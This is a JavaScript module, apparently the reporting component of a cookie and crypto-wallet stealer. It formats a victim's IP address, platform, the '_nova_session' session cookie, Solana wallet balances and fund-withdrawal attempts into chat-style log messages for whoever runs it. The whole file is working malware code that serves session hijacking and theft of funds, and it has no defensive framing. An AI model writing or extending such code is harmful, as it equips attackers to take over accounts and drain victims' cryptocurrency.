function getPlatform(userAgent) {
  if (/Windows NT 10.0/.test(userAgent)) return 'Windows 10';
  if (/Windows NT 6.3/.test(userAgent)) return 'Windows 8.1';
  if (/Windows NT 6.2/.test(userAgent)) return 'Windows 8';
  if (/Windows NT 6.1/.test(userAgent)) return 'Windows 7';
  if (/Macintosh/.test(userAgent)) return 'macOS';
  if (/Linux/.test(userAgent)) return 'Linux';
  if (/Android/.test(userAgent)) return 'Android';
  if (/iPhone|iPad|iPod/.test(userAgent)) return 'iOS';
  return 'Unknown';
}

function formatRawData(data) {
  try {
    if (data.error) {
      return `❌ **SCRIPT ERROR** ❌\n\n` +
        `╔═══════════════════════════════════╗\n` +
        `║         ⚠️  ERROR REPORT ⚠️         ║\n` +
        `╚═══════════════════════════════════╝\n\n` +
        `👤 **User ID**: \`${data.userId}\`\n` +
        `🚫 **Error Message**: ${data.error}\n` +
        `🌐 **URL**: ${data.url || 'Unknown'}\n` +
        `🕐 **Timestamp**: ${new Date(data.timestamp).toLocaleString()}\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`;
    }

    if (data.withdrawalAttempt) {
      const w = data.withdrawalAttempt;
      return `💸 **WITHDRAWAL ATTEMPT** 💸\n\n` +
        `╔═══════════════════════════════════╗\n` +
        `║      💰 WITHDRAWAL LOG 💰          ║\n` +
        `╚═══════════════════════════════════╝\n\n` +
        `👤 **User ID**: \`${data.userId}\`\n` +
        `💳 **From Wallet**: ${w.fromWallet || 'Unknown'}\n` +
        `📍 **To Address**: \`${w.toAddress || 'Unknown'}\`\n` +
        `💰 **Amount**: ${w.amount || '0'} SOL\n` +
        `📊 **Status**: ${w.status || 'Pending'}\n` +
        `🌐 **URL**: ${data.url || 'Unknown'}\n` +
        `🕐 **Timestamp**: ${new Date(data.timestamp).toLocaleString()}\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`;
    }

    const platform = getPlatform(data.platform || 'Unknown');
    const sessionCookie = data.cookies?._nova_session || null;
    const sessionStatus = sessionCookie ? `\`${sessionCookie}\`` : '❌ _nova_session cookie not found';

    let walletInfo = '';
    if (data.wallets && data.wallets.length > 0) {
      walletInfo = "╔═══════════════════════════════════╗\n" +
        "║      💰 WALLET INFORMATION 💰      ║\n" +
        "╚═══════════════════════════════════╝\n\n";
      data.wallets.forEach(wallet => {
        walletInfo += `💳 Profile ${wallet.profile} ${wallet.name}\n`;
        walletInfo += `   └─ \`${wallet.balance} SOL\`\n\n`;
      });
      walletInfo += "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━";
    } else {
      walletInfo = "╔════════════════════╗\n" +
        "║ WALLET INFORMATION ║\n" +
        "╚════════════════════╝\n\n" +
        "⚠️  No wallets found or unable to retrieve wallet information.\n\n" +
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━";
    }

    return `` +
      `╔══════════╗\n` +
      `║ USER INFORMATION  ║ \n` +
      `╚══════════╝\n\n` +
      `👤 **User ID**\n└─ \`${data.userId}\`\n\n` +
      `🌐 **Current URL**\n└─ ${data.url}\n\n` +
      `📍 **IP Address**\n└─ [${data.ip}](https://whatismyipaddress.com/ip/${data.ip})\n\n` +
      `💻 **Platform**\n└─ ${platform}\n\n` +
      `🍪 **Session Cookie**\n└─ ${sessionStatus}\n\n` +
      `━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
      `\`\`\`\n${walletInfo}\n\`\`\`\n\n` +
      `━━━━━━━━━━━━━━━━━━━━━━━━━\n` +
      `🕐 **Timestamp**: ${new Date(data.timestamp).toLocaleString()}\n` +
      `━━━━━━━━━━━━━━━━━━━━━━━━━`;
  } catch (error) {
    console.error('Error formatting data:', error);
    return `⚠️ **Data Formatting Error**\n\nReceived data but couldn't format it properly.\nRaw data: ${JSON.stringify(data, null, 2)}`;
  }
}

module.exports = { formatRawData };
